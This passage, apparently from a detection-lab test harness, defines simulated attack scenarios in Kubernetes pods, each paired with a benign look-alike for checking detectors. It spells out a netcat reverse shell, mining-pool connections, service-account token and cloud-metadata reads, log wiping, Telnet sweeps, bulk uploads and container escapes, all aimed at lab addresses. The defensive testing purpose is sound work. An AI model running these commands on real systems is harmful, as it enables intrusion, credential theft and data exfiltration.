      `${copyAs('/opt/coin', 'xmrig', 'nc', 'sh')}; nslookup -type=a ${POOL} ${NAMES} >/dev/null; ${goesOn(`sleep 1800 | /opt/coin/nc ${out(9)} 3333`)}`,
    ),
    find: { name: 'lab-p-coin', path: '/opt/coin/xmrig', signs: ['pool', 'miner'] },
    level: 'break-in',
    twin: 'an app that talks to its own server on the same port',
    twinRun: inPod(
      'lab-calm',
      `nslookup -type=a backup.lab.example ${NAMES} >/dev/null; ${goesOn(`sleep 600 | nc ${out(10)} 3333`)}`,
    ),
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    clean: fresh('lab-p-coin'),
  },
  {
    check: 'server_shell',
    does: 'a query makes PostgreSQL run a program',
    run: `kubectl -n ${NS} exec deploy/lab-base -- psql -U postgres -qc "COPY (SELECT 1) TO PROGRAM 'cat > /dev/null'" </dev/null`,
    find: { name: 'lab-base', by: 'postgres' },
    level: 'odd',
    twin: 'a PostgreSQL that has always saved its log with a script of its own',
    quietAll: { name: 'lab-base-saves' },
    answer: 'done',
    clean: ':',
  },
  {
    check: 'fake_kernel_name',
    does: 'a program in a pod calls itself one of the kernel’s threads',
    run: inPod(
      'lab-p-false',
      goesOn(
        python(
          "import os,sys; os.execv(sys.executable,['[kworker/0:1]','-c','import time; time.sleep(1800)'])",
        ),
      ),
    ),
    find: { name: 'lab-p-false' },
    level: 'break-in',
    twin: 'a worker that puts its own name in brackets, as Celery does',
    twinRun: inPod(
      'lab-watches',
      goesOn(
        python(
          "import os,sys; os.execv(sys.executable,['[celeryd: lab]','-c','import time; time.sleep(600)'])",
        ),
      ),
    ),
    quietAll: { name: 'lab-watches' },
    over: 'ended',
    clean: fresh('lab-p-false'),
  },
  {
    check: 'reverse_shell',
    does: 'a pod’s shell takes its orders from an address outside',
    run: inPod('lab-p-back', goesOn(`nc ${out(22)} 4444 -e /bin/sh`)),
    find: { name: 'lab-p-back', tied: true },
    level: 'break-in',
    twin: 'somebody runs a command in a pod for a minute',
    twinRun: `(${inPod('lab-calm', 'sleep 50')} >/dev/null 2>&1 &)`,
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    answer: 'done',
    clean: fresh('lab-p-back'),
  },
  {
    check: 'exec_not_in_image',
    does: 'a pod runs a program its image never had',
    run: inPod(
      'lab-p-new',
      `${copyAs('/opt/lab', 'lab-tool', 'sleep')}; ${goesOn('/opt/lab/sleep 1800')}`,
    ),
    find: { name: 'lab-p-new', path: '/opt/lab/lab-tool' },
    level: 'odd',
    twin: 'somebody installs a program with apk in a pod and lets it run',
    twinRun: inPod(
      'lab-watches',
      `apk add --no-cache bash >/dev/null 2>&1; ${goesOn('bash -c "sleep 600; true"')}`,
    ),
    quietAll: { name: 'lab-watches' },
    says: { 0: /lab-p-new-/ },
    over: 'ended',
    clean: fresh('lab-p-new'),
  },
  {
    check: 'container_shell',
    does: 'somebody opens a shell in a pod',
    run: typed(`kubectl -n ${NS} exec -it deploy/lab-p-shell -- sh -c 'sleep 2'`),
    find: { name: 'lab-p-shell' },
    level: 'odd',
    twin: 'probes and scripts run commands in pods all day',
    twinRun: `for i in $(seq 8); do ${inPod('lab-calm', 'wget -qO- http://127.0.0.1/ >/dev/null')}; done`,
    quietAll: { name: 'lab-calm' },
    answer: 'done',
    clean: ':',
  },
  {
    check: 'scan_tool',
    does: 'a program that looks for open ports on whole networks is started in a pod',
    run: inPod(
      'lab-p-scan',
      `${copyAs('/opt/scan', 'masscan', 'sleep')}; ${goesOn('/opt/scan/sleep 1800')}`,
    ),
    find: { name: 'lab-p-scan', path: '/opt/scan/masscan' },
    level: 'odd',
    twin: 'an app looks whether its neighbour answers',
    twinRun: inPod('lab-calm', 'for i in 1 2 3 4 5; do nc -z -w 2 kubernetes.default 443; done'),
    quietAll: { name: 'lab-calm' },
    answer: 'done',
    clean: fresh('lab-p-scan'),
  },
  {
    check: 'secrets_read',
    does: 'a shell in a pod reads the pod’s own token',
    run: inPod(
      'lab-p-token',
      'cat /var/run/secrets/kubernetes.io/serviceaccount/token > /dev/null',
    ),
    find: { name: 'lab-p-token', file: 'token' },
    level: 'odd',
    twin: 'an app that asks the cluster all day reads its token',
    quietAll: { name: 'lab-watches' },
    answer: 'done',
    clean: ':',
  },
  {
    check: 'logs_wiped',
    turn: 'the node’s logs',
    does: 'a pod that has the node’s logs empties one',
    run: `echo x >> /var/log/btmp; ${inPod('lab-p-wipe', ': > /lab/btmp')}`,
    find: { name: 'lab-p-wipe', file: 'btmp' },
    level: 'odd',
    twin: 'logrotate puts the node’s logs away, and an app empties its own',
    twinRun: `logrotate -f /etc/logrotate.conf >/dev/null 2>&1 || true; ${inPod('lab-calm', 'echo x > /var/log/syslog; : > /var/log/syslog')}`,
    quietAll: [{ file: 'syslog' }, { file: 'auth.log' }, { name: 'lab-calm' }],
    answer: 'done',
    clean: ':',
  },
  {
    check: 'mining_pool',
    does: 'a pod’s own program connects to a mining pool',
    run: inPod(
      'lab-p-pool',
      `nslookup -type=a ${POOL} ${NAMES} >/dev/null; ${goesOn(`sleep 1800 | nc ${out(9)} 3333`)}`,
    ),
    find: { name: 'lab-p-pool' },
    level: 'break-in',
    twin: 'an app that talks to its own server on the same port',
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    clean: fresh('lab-p-pool'),
  },
  {
    check: 'tor',
    needs: 'relay',
    does: 'a pod connects to where the Tor network is entered (a relay of the lab’s own)',
    run: inPod('lab-p-onion', goesOn(`sleep 1800 | nc ${out(13)} 9001`)),
    find: { name: 'lab-p-onion' },
    level: 'odd',
    twin: 'an app reads a website on the same address',
    twinRun: inPod('lab-calm', goesOn(`sleep 600 | nc ${out(13)} 443`)),
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    clean: fresh('lab-p-onion'),
  },
  {
    check: 'raw_ip',
    patience: 12,
    does: 'a pod calls an address without a name every 15 seconds',
    run: inPod('lab-p-raw', goesOn(`while sleep 15; do nc -z -w 2 ${out(24)} 8443; done`)),
    find: { name: 'lab-p-raw' },
    level: 'odd',
    twin: 'an app calls a server with a name as often',
    twinRun: inPod(
      'lab-watches',
      `nslookup -type=a api.lab.example ${NAMES} >/dev/null; ${goesOn(`while sleep 15; do nc -z -w 2 ${out(17)} 8443; done`)}`,
    ),
    quietAll: { name: 'lab-watches' },
    answer: 'ours',
    clean: fresh('lab-p-raw'),
  },
  {
    check: 'large_upload',
    patience: 8,
    does: 'a pod sends 140 MB to an address nobody sent anything to before',
    run: inPod(
      'lab-p-sender',
      goesOn(
        `{ for i in $(seq 35); do head -c 4000000 /dev/zero; sleep 1; done; sleep 600; } | nc ${out(25)} 8443`,
      ),
    ),
    find: { name: 'lab-p-sender' },
    level: 'odd',
    twin: 'an app sends a little to a new address',
    twinRun: inPod(
      'lab-calm',
      goesOn(`{ head -c 4000000 /dev/zero; sleep 600; } | nc ${out(18)} 8443`),
    ),
    quietAll: { name: 'lab-calm' },
    answer: 'ours',
    clean: fresh('lab-p-sender'),
  },
  {
    check: 'attacking_others',
    does: 'a pod tries 80 addresses on Telnet’s port within a second',
    run: inPod(
      'lab-p-doors',
      goesOn(`for i in $(seq 170 249); do nc -w 1 198.51.100.$i 23 & done; sleep 1800`),
    ),
    find: { name: 'lab-p-doors', port: 23 },
    level: 'break-in',
    twin: 'a tool goes over SSH to 70 servers of the team, and all of them answer',
    twinRun: inPod(
      'lab-watches',
      goesOn(`for i in $(seq 100 169); do sleep 5 | nc -w 6 198.51.100.$i 22 & done; sleep 30`),
    ),
    quietAll: { name: 'lab-watches' },
    over: 'ended',
    answer: 'done',
    clean: fresh('lab-p-doors'),
  },
  {
    check: 'database_calls_out',
    patience: 6,
    does: 'a Redis that never called anybody connects to the outside',
    run: `kubectl -n ${NS} exec deploy/lab-store -- sh -c '${goesOn(`sleep 600 | nc ${out(26)} 8443`)}' </dev/null`,
    find: { name: 'lab-store' },
    level: 'odd',
    twin: 'an app beside it calls out, which is an app’s work',
    twinRun: inPod('lab-calm', goesOn(`sleep 600 | nc ${out(17)} 8443`)),
    quietAll: { name: 'lab-calm' },
    answer: 'ours',
    clean: fresh('lab-store'),
  },
  {
    check: 'cloud_keys',
    does: 'a pod asks for the keys a cloud gives its node',
    run: inPod('lab-p-cloud', 'wget -qO- -T 5 http://169.254.169.254/latest/meta-data/ >/dev/null'),
    find: { name: 'lab-p-cloud' },
    level: 'odd',
    twin: 'the node itself asks, as cloud-init does at every start',
    twinRun: start(
      'lab-cloud-init',
      'python3 -c "import urllib.request as u; u.urlopen(\'http://169.254.169.254/latest/meta-data/\', timeout=5).read()"; sleep 90',
    ),
    quietAll: { name: 'lab-cloud-init.service' },
    answer: 'done',
    clean: noUnit('lab-cloud-init'),
  },
  {
    check: 'container_escape',
    does: 'a program in a pod without full power gets onto the node itself',
    run: `kubectl -n ${NS} exec deploy/lab-p-loose -- ${outOf} </dev/null`,
    find: { name: 'lab-p-loose' },
    level: 'break-in',
    twin: 'the kubelet itself goes into a pod for each command',
    twinRun: `for i in $(seq 8); do ${inPod('lab-calm', 'true')}; done`,
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    answer: 'done',
    clean: fresh('lab-p-loose'),
  },
  {
    check: 'container_escape',
    does: 'one with full power does it, which it may',
    run: `kubectl -n ${NS} exec deploy/lab-p-full -- ${outOf} </dev/null`,
    find: { name: 'lab-p-full', powerful: true },
    level: 'odd',
    twin: 'the cluster’s own network and storage helpers do it all day',
    quietAll: { namespace: 'kube-system' },
    over: 'ended',
    answer: 'done',
    clean: fresh('lab-p-full'),
  },
];

export const INSIDE = [
  ...SERVERS.map((r) => ({ side: 'servers', ...r })),
  ...KUBERNETES.map((r) => ({ side: 'kubernetes', vm: 'node', ...r })),
];

/** What people and programs do every day and which looks a little like the rows. */
export const INSIDE_DAY = [
  {
    vm: 'rocky',
    does: 'Ansible runs its modules from a hidden folder, over SSH from the office',
    run: `ip netns exec office ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -i /opt/lab/key -o BatchMode=yes lab-day@192.0.2.1 'mkdir -p ~/.ansible/tmp/ansible-tmp-1/; echo "import time; time.sleep(3)" > ~/.ansible/tmp/ansible-tmp-1/AnsiballZ_setup.py; python3 ~/.ansible/tmp/ansible-tmp-1/AnsiballZ_setup.py; rm -rf ~/.ansible' </dev/null`,
  },
  {
    vm: 'debian',
    does: 'an upgrade puts new programs in the place of running ones',
    run: `${APT} install -y --reinstall openssh-server redis-server >/dev/null 2>&1`,
  },
  {
    vm: 'ubuntu',
    does: 'a build compiles in /tmp and runs its tests there',
    run: `d=$(mktemp -d /tmp/go-build1234567.XXXX); cp /bin/bash $d/app.test; $d/app.test -c 'sleep 20'; rm -rf $d`,
  },
];

/** What a machine needs before its rows, ten minutes before the first: what is known then is ordinary. */
export const INSIDE_READY = (vm) => `${OUTSIDE}
${
  {
    ubuntu: `${container('lab-calm', '', web)}
${container('lab-box', '', web)}
${container('lab-spare', '', web)}
${container('lab-keys', '', web)}
${container('lab-store', '', store)}
${container('lab-loose', LOOSE, plain, 'sleep 30d')}
${container('lab-full', '--privileged --pid=host', plain, 'sleep 30d')}
${container('lab-full-too', '--privileged --pid=host', plain, 'sleep 30d')}
${container(
  'lab-base',
  `-e POSTGRES_PASSWORD=lab-only --health-interval 30s --health-cmd "psql -U postgres -qc 'CREATE TABLE IF NOT EXISTS lab (n int)' -qc 'INSERT INTO lab VALUES (1)' -qc 'SELECT pg_switch_wal()'"`,
  base,
  "-c archive_mode=on -c 'archive_command=true %p' -c archive_timeout=30",
)}
cp --remove-destination /bin/bash /usr/local/bin/lab-nightly
[ -p /opt/lab/run/never ] || mkfifo /opt/lab/run/never
echo 'exec 3<>/dev/tcp/${out(19)}/8443 4<>/opt/lab/run/never; for i in {1..35}; do printf %4000000s >&3; read -t 1 -u 4 x; done; exit 0' > /opt/lab/run/lab-nightly.sh
printf '[Service]\\nType=oneshot\\nExecStart=/usr/local/bin/lab-nightly /opt/lab/run/lab-nightly.sh\\n' > /run/systemd/system/lab-nightly.service
systemctl daemon-reload; systemctl start --no-block lab-nightly`,
    // Other rows change /etc while it reads: that is no failure of a backup.
    rocky: `printf '[Service]\\nType=oneshot\\nSuccessExitStatus=1\\nExecStart=/usr/bin/tar -cf /dev/null /etc\\n' > /run/systemd/system/lab-nightly.service
systemctl daemon-reload; systemctl start lab-nightly`,
    debian: `cp --remove-destination /bin/sleep /usr/local/bin/lab-daemon; ${unit('lab-daemon', '/usr/local/bin/lab-daemon 30d')}`,
    // Its pod is made anew: what a run before this one installed in it, no agent remembers.
    node: `${apply(...PODS)}
kubectl -n ${NS} rollout restart deployment/lab-watches >/dev/null
for n in ${PODS.map((p) => p.metadata.name).join(' ')}; do kubectl -n ${NS} rollout status deployment/$n --timeout=240s >/dev/null; done`,
  }[vm]
}`;

/** Takes away what INSIDE_READY made. */
export const INSIDE_GONE = (vm) =>
  `${noUnit('lab-outside', 'lab-nightly', 'lab-daemon')}
${gone('/run/systemd/system/lab-nightly.service', '/usr/local/bin/lab-daemon', '/usr/local/bin/lab-nightly')}; systemctl daemon-reload
${
  vm === 'ubuntu'
    ? noContainer(
        'lab-calm',
        'lab-box',
        'lab-spare',
        'lab-keys',
        'lab-store',
        'lab-loose',
        'lab-full',
        'lab-full-too',
        'lab-base',
      )
    : vm === 'node'
      ? noApp(...PODS.map((p) => p.metadata.name))
      : ''
}`;
